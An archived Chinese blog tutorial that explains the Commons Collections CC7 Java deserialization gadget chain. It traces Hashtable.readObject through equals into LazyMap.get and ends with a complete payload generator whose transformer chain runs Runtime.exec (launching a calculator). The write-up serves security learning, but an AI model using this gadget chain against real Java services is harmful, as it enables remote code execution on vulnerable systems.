---
title: JAVA反序列化——CC7链及CC链总结
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/04/18/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC7%E9%93%BE
published_at: '2024-04-18'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: 跟CC5一样，也是利用CC1的LazyMap.get及之后的部分，也是只改了开头。 这次是利用Hashtable.readObject方法，这个类是可以序列化的。 寻找在AbstractMap类里的equals方法调用了get方法：
  12345678public boolean equals(Object o) { …...
license: 版权归原作者所有
content_hash: sha256:30f6b9f0cc123eecf6fa9a37ad93aa921ed3e62d9504c84a6093665263c38637
---

> **原文标题**：JAVA反序列化——CC7链及CC链总结
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/04/18/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC7%E9%93%BE>
> **发布日期**：2024-04-18 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

跟CC5一样，也是利用CC1的LazyMap.get及之后的部分，也是只改了开头。

这次是利用Hashtable.readObject方法，这个类是可以序列化的。

# 寻找

在AbstractMap类里的equals方法调用了get方法：

```java
public boolean equals(Object o) {
    …………
            if (value == null) {
                if (!(m.get(key)==null && m.containsKey(key)))   //调用get
                    return false;
…………
    return true;
}
```

在Hashtable类的reconstitutionPut方法调用了equals方法：

```java
private void reconstitutionPut(Entry<?,?>[] tab, K key, V value) throws StreamCorruptedException{
      …………
        for (Entry<?,?> e = tab[index] ; e != null ; e = e.next) {
            if ((e.hash == hash) && e.key.equals(key)) {      //调用equals
                throw new java.io.StreamCorruptedException();
            }
        }
…………
    }
```

在本类的readObject调用了reconstitutionPut方法：

```java
private void readObject(java.io.ObjectInputStream s) throws IOException, ClassNotFoundException{
        …………
        reconstitutionPut(table, key, value);
}
```

# 构造

看一下equals方法

```java
public boolean equals(Object o) {
    //判断1是否为同一对象
    if (o == this)
        return true;
    //判断2运行类型是否不是Map
    if (!(o instanceof Map))
        return false;
    //向上转型
    Map<?,?> m = (Map<?,?>) o;
    //判断HashMap的元素的个数size
    if (m.size() != size())
        return false;

    try {
        //获取HashMap的迭代器
        Iterator<Entry<K,V>> i = entrySet().iterator();
        while (i.hasNext()) {
            //获取每个元素（Node）
            Entry<K,V> e = i.next();
            //获取key和value
            K key = e.getKey();
            V value = e.getValue();
            //判断3如果value为null，则判断key
            if (value == null) {
                if (!(m.get(key)==null && m.containsKey(key)))
                    return false;
            } else {
            //如果value不为null，判断value内容是否相同
                if (!value.equals(m.get(key)))
                    return false;
            }
        }
    } catch (ClassCastException unused) {
        return false;
    } catch (NullPointerException unused) {
        return false;
    }

    return true;
}
```

它进行了三个判断：

> 1. 判断是否为同一对象
> 2. 判断对象的运行类型
> 3. 判断Map中元素的个数

当以上三个判断都不满足的情况下，则进一步判断Map中的元素，也就是判断元素的key和value的内容是否相同，在value不为null的情况下，m会调用get方法获取key的内容，虽然对象o向上转型成Map类型，但是m对象本质上是一个LazyMap。因此m对象调用get方法时实际上是调用了LazyMap的get方法。

看看Hashtable的readObject方法，这个方法没什么需要注意的：

```java
private void readObject(java.io.ObjectInputStream s) throws IOException, ClassNotFoundException {
    // Read in the length, threshold, and loadfactor
    s.defaultReadObject();

    // 读取table数组的容量
    int origlength = s.readInt();
    //读取table数组的元素个数
    int elements = s.readInt();

    //计算table数组的length
    int length = (int)(elements * loadFactor) + (elements / 20) + 3;
    if (length > elements && (length & 1) == 0)
        length--;
    if (origlength > 0 && length > origlength)
        length = origlength;
    //根据length创建table数组
    table = new Entry<?,?>[length];
    threshold = (int)Math.min(length * loadFactor, MAX_ARRAY_SIZE + 1);
    count = 0;

    //反序列化，还原table数组
    for (; elements > 0; elements--) {
        @SuppressWarnings("unchecked")
            K key = (K)s.readObject();
        @SuppressWarnings("unchecked")
            V value = (V)s.readObject();
        reconstitutionPut(table, key, value);
    }
}
```

我们再来看看reconstitutionPut方法：

```java
private void reconstitutionPut(Entry<?,?>[] tab, K key, V value) throws StreamCorruptedException {
	//value不能为null
       if (value == null) {
           throw new java.io.StreamCorruptedException();
       }

	//重新计算key的hash值
       int hash = key.hashCode();
	//根据hash值计算存储索引
       int index = (hash & 0x7FFFFFFF) % tab.length;
	//判断元素的key是否重复
       for (Entry<?,?> e = tab[index] ; e != null ; e = e.next) {
		//如果key重复则抛出异常
           if ((e.hash == hash) && e.key.equals(key)) {
               throw new java.io.StreamCorruptedException();
           }
       }
       //key不重复则将元素添加到table数组中
       @SuppressWarnings("unchecked")
           Entry<K,V> e = (Entry<K,V>)tab[index];
       tab[index] = new Entry<>(hash, key, value, e);
       count++;
   }
```

reconstitutionPut方法首先对value进行不为null的校验，否则抛出反序列化异常，然后根据key计算出元素在table数组中的存储索引，判断元素在table数组中是否重复，如果重复则抛出异常，如果不重复则将元素转换成Entry并添加到tabl数组中。

CC7利用链的漏洞触发的关键就在reconstitutionPut方法中，该方法在判断重复元素的时候校验了两个元素的hash值是否一样，然后接着key会调用equals方法判断key是否重复时就会触发漏洞。

> 需要注意的是，在添加第一个元素时并不会进入if语句调用equals方法进行判断，因此Hashtable中的元素至少为2个并且元素的hash值也必须相同的情况下才会调用equals方法，否则不会触发漏洞。

---

所以我们这里至少需要两个map：

```java
HashMap hashMap1 = new HashMap();
HashMap hashMap2 = new HashMap();

Map LazyMap1=LazyMap.decorate(hashMap1,chainedTransformer);
LazyMap1.put("aa",1);
Map LazyMap2 = LazyMap.decorate(hashMap2, chainedTransformer);
LazyMap2.put("bb",1);

Hashtable hashtable = new Hashtable();
hashtable.put(LazyMap1,1);
hashtable.put(LazyMap2,1);
```

#### 前面我们说过触发漏洞还有一个前提：两个元素的hash值必须相同。

在反序列化时，reconstitutionPut方法中的if判断中两个元素的hash值必须相同的情况下，才会调用eauals方法。这也是为什么我们在构造利用链的时候必须添加两个两个元素，虽然这两个元素的hash值是一样的，但本质上是两个不同的元素。

可以打印出两个元素的hash：

```java
System.out.println(LazyMap1.hashCode());
System.out.println(LazyMap2.hashCode());
```

这里给出两组hash相同的值：

```
yy与zZ
Ea与FB
```

#### 关于lazyMap2集合中的第二个元素（yy=yy）从何而来

Hashtable在添加第二个元素时，lazyMap2集合会“莫名其妙”添加一个元素yy，后面仔细跟踪了Hashtable添加元素的过程才发现，Hashtable在调用put方法添加元素的时候会调用equals方法判断是否为同一对象，而在equals中会调用LazyMap的get方法put一个元素yy：

![image-20240418192255444](./images/01.webp)

![image-20240418192306401](./images/02.webp)

```java
hashtable.put(LazyMap2,1);
```

这句代码执行完毕后，LazyMap2里就有了两个元素，zZ和yy。

![image-20240418192412105](./images/03.webp)

当在反序列化时，reconstitutionPut方法在还原table数组时会调用equals方法判断重复元素，由于AbstractMap抽象类的equals方法校验的时候更为严格，会判断Map中元素的个数，由于lazyMap2和lazyMap1中的元素个数不一样则直接返回false，那么也就不会触发漏洞。

![20210823095600172](./images/04.webp)

因此在构造CC7利用链的payload代码时，Hashtable在添加第二个元素后，lazyMap2需要调用remove方法删除元素yy才能触发漏洞。

```java
lazyMap2.remove("yy");
```

![image-20240418192449262](./images/05.webp)

# 完整CC7链：

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;

public class CC7 {
    public static void main(String[] args) throws Exception {

        //序列化InvokerTransformer，反射调用exec函数执行命令。
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"mate-calc"})
        };
        ChainedTransformer chainedTransformer =  new ChainedTransformer(transformers);

        HashMap hashMap1 = new HashMap();
        HashMap hashMap2 = new HashMap();

        Map LazyMap1=LazyMap.decorate(hashMap1,chainedTransformer);
        LazyMap1.put("yy",1);
        Map LazyMap2 = LazyMap.decorate(hashMap2, chainedTransformer);
        LazyMap2.put("zZ",1);

        Hashtable hashtable = new Hashtable();
        hashtable.put(LazyMap1,1);
        hashtable.put(LazyMap2,1);
        LazyMap2.remove("yy");

        serialize(hashtable);
    }

    public static void serialize(Object obj) throws IOException{
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("serialize"));
        oos.writeObject(obj);
    }
}
```

# 总结

断断续续学了一周，总算是把7条CC链学完了，成功迈出了学习java安全的第一步，下面就是做题和其他的链子了。总的来说CC链学会调试，学会基本方法和思路来说不是很难，很多链子都是互相相似的，比如CC1与CC5、CC7等。重要的链子就是CC1、CC3、CC6这三条，CC1的动态代理，CC3的代码执行。

学不懂多看几遍视频，多看几篇文章，虽然很难，慢慢啃肯定是没问题的，更何况我们是站在前人的肩膀上。

---

**自己有了光芒才配得上自己追逐的星星。**

---

继续加油吧！

最后附上CC链的思维导图：

![CCchains](./images/06.webp)
